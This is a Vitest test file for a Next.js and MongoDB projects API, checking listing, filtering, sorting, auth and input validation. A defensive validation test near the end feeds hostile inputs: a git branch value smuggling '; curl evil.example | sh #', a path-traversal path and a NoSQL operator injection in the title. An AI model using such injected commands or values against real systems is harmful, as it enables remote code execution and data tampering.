import { describe, it, expect, beforeAll, afterAll, beforeEach } from 'vitest';
import mongoose from 'mongoose';
import { MongoMemoryServer } from 'mongodb-memory-server';
import { NextRequest } from 'next/server';
import { makeAuthCookie } from '@/test-utils/auth';

let mongod: MongoMemoryServer;
let Account: any;
let Project: any;
let testCookie: string;
let testUserId: mongoose.Types.ObjectId;

beforeAll(async () => {
  mongod = await MongoMemoryServer.create();
  process.env.MONGODB_URI = mongod.getUri();
  process.env.JWT_SECRET = 'test-secret-projects-route';

  const { connectDB } = await import('@/lib/db');
  await connectDB();

  Account = (await import('@/models/Account')).default;
  Project = (await import('@/models/Project')).default;

  const account = await Account.create({
    name: 'Test User',
    email: 'test-projects-route@example.com',
    status: 'active',
  });
  testUserId = account._id;
  testCookie = await makeAuthCookie(account._id.toString());
});

afterAll(async () => {
  await mongoose.disconnect();
  await mongod.stop();
  delete process.env.MONGODB_URI;
  delete process.env.JWT_SECRET;
});

beforeEach(async () => {
  await Project.deleteMany({});
});

describe('GET /api/projects', () => {
  it('returns only active projects by default', async () => {
    const { GET } = await import('./route');

    await Project.create([
      { title: 'Active Project', status: 'active', tracking_mode: 'manual', created_by: testUserId },
      { title: 'Archived Project', status: 'archived', tracking_mode: 'manual', created_by: testUserId },
    ]);

    const req = new NextRequest('http://localhost/api/projects', {
      headers: { Cookie: testCookie },
    });
    const res = await GET(req, { params: Promise.resolve({}) });
    const body = await res.json();

    expect(res.status).toBe(200);
    expect(body.projects).toHaveLength(1);
    expect(body.projects[0].title).toBe('Active Project');
  });

  it('filters by tag slug using ?tags= query param', async () => {
    const { GET } = await import('./route');

    await Project.create([
      {
        title: 'React Project',
        status: 'active',
        tracking_mode: 'manual',
        tags: [{ slug: 'react', label: 'React' }],
        created_by: testUserId,
      },
      {
        title: 'Plain Project',
        status: 'active',
        tracking_mode: 'manual',
        tags: [],
        created_by: testUserId,
      },
    ]);

    const req = new NextRequest('http://localhost/api/projects?tags=react', {
      headers: { Cookie: testCookie },
    });
    const res = await GET(req, { params: Promise.resolve({}) });
    const body = await res.json();

    expect(res.status).toBe(200);
    expect(body.projects).toHaveLength(1);
    expect(body.projects[0].title).toBe('React Project');
  });

  it('searches by title case-insensitively using ?search=', async () => {
    const { GET } = await import('./route');

    await Project.create([
      { title: 'My Awesome App', status: 'active', tracking_mode: 'manual', created_by: testUserId },
      { title: 'Other Project', status: 'active', tracking_mode: 'manual', created_by: testUserId },
    ]);

    const req = new NextRequest('http://localhost/api/projects?search=awesome', {
      headers: { Cookie: testCookie },
    });
    const res = await GET(req, { params: Promise.resolve({}) });
    const body = await res.json();

    expect(res.status).toBe(200);
    expect(body.projects).toHaveLength(1);
    expect(body.projects[0].title).toBe('My Awesome App');
  });

  it('returns projects sorted by activity score descending', async () => {
    const { GET } = await import('./route');
    const ActivityLog = (await import('@/models/ActivityLog')).default;

    await Project.create({
      title: 'Low Score Project',
      status: 'active',
      tracking_mode: 'manual',
      created_by: testUserId,
    });
    const proj2 = await Project.create({
      title: 'High Score Project',
      status: 'active',
      tracking_mode: 'manual',
      created_by: testUserId,
    });

    const today = new Date().toISOString().split('T')[0];
    await ActivityLog.create({
      project_id: proj2._id,
      date: today,
      total_changes: 100,
    });

    // Backdate both projects past the 7-day "new" window so the order comes
    // from activity alone (a brand-new project with no activity sorts first by
    // design, tier 0).
    const lastMonth = new Date(Date.now() - 30 * 86_400_000);
    await Project.collection.updateMany(
      { title: { $in: ['Low Score Project', 'High Score Project'] } },
      { $set: { created_at: lastMonth } },
    );

    const req = new NextRequest('http://localhost/api/projects', {
      headers: { Cookie: testCookie },
    });
    const res = await GET(req, { params: Promise.resolve({}) });
    const body = await res.json();

    expect(res.status).toBe(200);
    expect(body.projects[0].title).toBe('High Score Project');
    expect(body.projects[1].title).toBe('Low Score Project');
  });

  it('attaches the leaf-only completion rollup and strips the full todos tree (E-14 lean payload)', async () => {
    const { GET } = await import('./route');

    await Project.create({
      title: 'With Todos',
      status: 'active',
      tracking_mode: 'manual',
      created_by: testUserId,
      todos: [
        // leaf top-level task (counts) — done
        { text: 'Leaf', completed: true, subtodos: [] },
        // section header (NOT counted) with two subtodos — one done
        {
          text: 'Section',
          completed: false,
          subtodos: [
            { text: 's1', completed: true },
            { text: 's2', completed: false },
          ],
        },
      ],
    });

    const req = new NextRequest('http://localhost/api/projects', {
      headers: { Cookie: testCookie },
    });
    const res = await GET(req, { params: Promise.resolve({}) });
    const body = await res.json();

    expect(res.status).toBe(200);
    const p = body.projects.find(
      (x: { title: string }) => x.title === 'With Todos',
    );
    expect(p).toBeTruthy();
    // todos tree is NOT shipped on the list/poll payload
    expect(p.todos).toBeUndefined();
    // leaf(✓) + s1(✓) + s2(✗) = 3 total, 2 done → 67%
    expect(p.completion).toEqual({ completed: 2, total: 3, percent: 67 });
  });

  it('returns 401 without auth token', async () => {
    const { GET } = await import('./route');

    const req = new NextRequest('http://localhost/api/projects');
    const res = await GET(req, { params: Promise.resolve({}) });

    expect(res.status).toBe(401);
  });
});

describe('POST /api/projects', () => {
  it('creates project and returns 201', async () => {
    const { POST } = await import('./route');

    const req = new NextRequest('http://localhost/api/projects', {
      method: 'POST',
      headers: {
        Cookie: testCookie,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ title: 'New Project', description: 'Test desc' }),
    });
    const res = await POST(req, { params: Promise.resolve({}) });
    const body = await res.json();

    expect(res.status).toBe(201);
    expect(body.project.title).toBe('New Project');
    expect(body.project.created_by.toString()).toBe(testUserId.toString());
  });

  it('refuses a tracked path when no TRACKED_PATHS_ROOT is set (tracked folders are off)', async () => {
    const { POST } = await import('./route');
    delete process.env.TRACKED_PATHS_ROOT;

    const req = new NextRequest('http://localhost/api/projects', {
      method: 'POST',
      headers: {
        Cookie: testCookie,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ title: 'Off Project', paths: [{ path: '/srv/checkouts/off-project', type: 'local', branch: null }] }),
    });
    const res = await POST(req, { params: Promise.resolve({}) });

    expect(res.status).toBe(400);
    expect((await res.json()).error).toBe(
      'Tracked folders are switched off on this server, so paths cannot be saved. Remove the path and try again.',
    );
  });

  it('derives tracking_mode auto when paths provided, manual when not', async () => {
    const { POST } = await import('./route');
    process.env.TRACKED_PATHS_ROOT = '/srv/checkouts';

    const reqAuto = new NextRequest('http://localhost/api/projects', {
      method: 'POST',
      headers: {
        Cookie: testCookie,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ title: 'Auto Project', paths: [{ path: '/srv/checkouts/auto-project', type: 'local', branch: null }] }),
    });
    const resAuto = await POST(reqAuto, { params: Promise.resolve({}) });
    delete process.env.TRACKED_PATHS_ROOT;
    const bodyAuto = await resAuto.json();

    expect(bodyAuto.project.tracking_mode).toBe('auto');

    const reqManual = new NextRequest('http://localhost/api/projects', {
      method: 'POST',
      headers: {
        Cookie: testCookie,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ title: 'Manual Project' }),
    });
    const resManual = await POST(reqManual, { params: Promise.resolve({}) });
    const bodyManual = await resManual.json();

    expect(bodyManual.project.tracking_mode).toBe('manual');
  });
});

describe('POST /api/projects: only the fields the project form sets', () => {
  async function create(body: unknown) {
    const { POST } = await import('./route');
    const req = new NextRequest('http://localhost/api/projects', {
      method: 'POST',
      headers: { Cookie: testCookie, 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });
    return POST(req, { params: Promise.resolve({}) });
  }

  it('ignores server-managed fields in the body', async () => {
    const stranger = new mongoose.Types.ObjectId();
    const res = await create({
      title: 'Mass Assignment Probe',
      created_by: stranger,
      contributors: [stranger],
      active_workers: [stranger],
      github_repos: [{ owner: 'some-org', name: 'private-repo', default_branch: 'main' }],
      status: 'archived',
      slug: 'hijacked-slug',
      activity_score: 9999,
      todos: [{ _id: 't1', text: 'planted' }],
    });
    expect(res.status).toBe(201);
    const stored = await Project.findOne({ title: 'Mass Assignment Probe' }).lean();
    expect(String(stored.created_by)).toBe(String(testUserId));
    expect(stored.contributors).toEqual([]);
    expect(stored.active_workers).toEqual([]);
    expect(stored.github_repos).toEqual([]);
    expect(stored.status).toBe('active');
    expect(stored.slug).not.toBe('hijacked-slug');
    expect(stored.todos).toEqual([]);
  });

  it('adds the creator as a contributor only through add_creator_as_contributor', async () => {
    const res = await create({ title: 'Creator Joins', add_creator_as_contributor: true });
    expect(res.status).toBe(201);
    const stored = await Project.findOne({ title: 'Creator Joins' }).lean();
    expect(stored.contributors.map(String)).toEqual([String(testUserId)]);
  });

  it('refuses paths that would reach the detection job unsafely, and a missing title', async () => {
    for (const paths of [
      [{ path: '/srv/app', type: 'git', branch: '; curl evil.example | sh #' }],
      [{ path: 'relative/dir', type: 'local' }],
      [{ path: '/srv/../etc', type: 'local' }],
      'not-an-array',
    ]) {
      expect((await create({ title: 'Bad Paths', paths })).status, JSON.stringify(paths)).toBe(400);
    }
    expect(await Project.countDocuments({ title: 'Bad Paths' })).toBe(0);
    expect((await create({ description: 'no title' })).status).toBe(400);
    expect((await create({ title: { $ne: null } })).status).toBe(400);
  });
});

describe('GET /api/projects: search and filters', () => {
  async function list(query: string) {
    const { GET } = await import('./route');
    const req = new NextRequest(`http://localhost/api/projects?${query}`, { headers: { Cookie: testCookie } });
    return GET(req, { params: Promise.resolve({}) });
  }

  it('matches the search text literally, so regex syntax neither errors nor matches everything', async () => {
    await Project.create({ title: 'Literal (Parens) Project', status: 'active', tracking_mode: 'manual', created_by: testUserId });
    const parens = await list(`search=${encodeURIComponent('(Parens)')}`);
    expect(parens.status).toBe(200);
    expect((await parens.json()).projects.map((p: { title: string }) => p.title)).toEqual(['Literal (Parens) Project']);
    const wildcard = await list(`search=${encodeURIComponent('.*')}`);
    expect(wildcard.status).toBe(200);
    expect((await wildcard.json()).projects).toEqual([]);
    expect((await list(`search=${encodeURIComponent('(a+)+$[')}`)).status).toBe(200);
  });

  it('answers 400, not 500, for a contributed_by that is not an id', async () => {
    expect((await list('contributed_by=not-an-id')).status).toBe(400);
  });
});
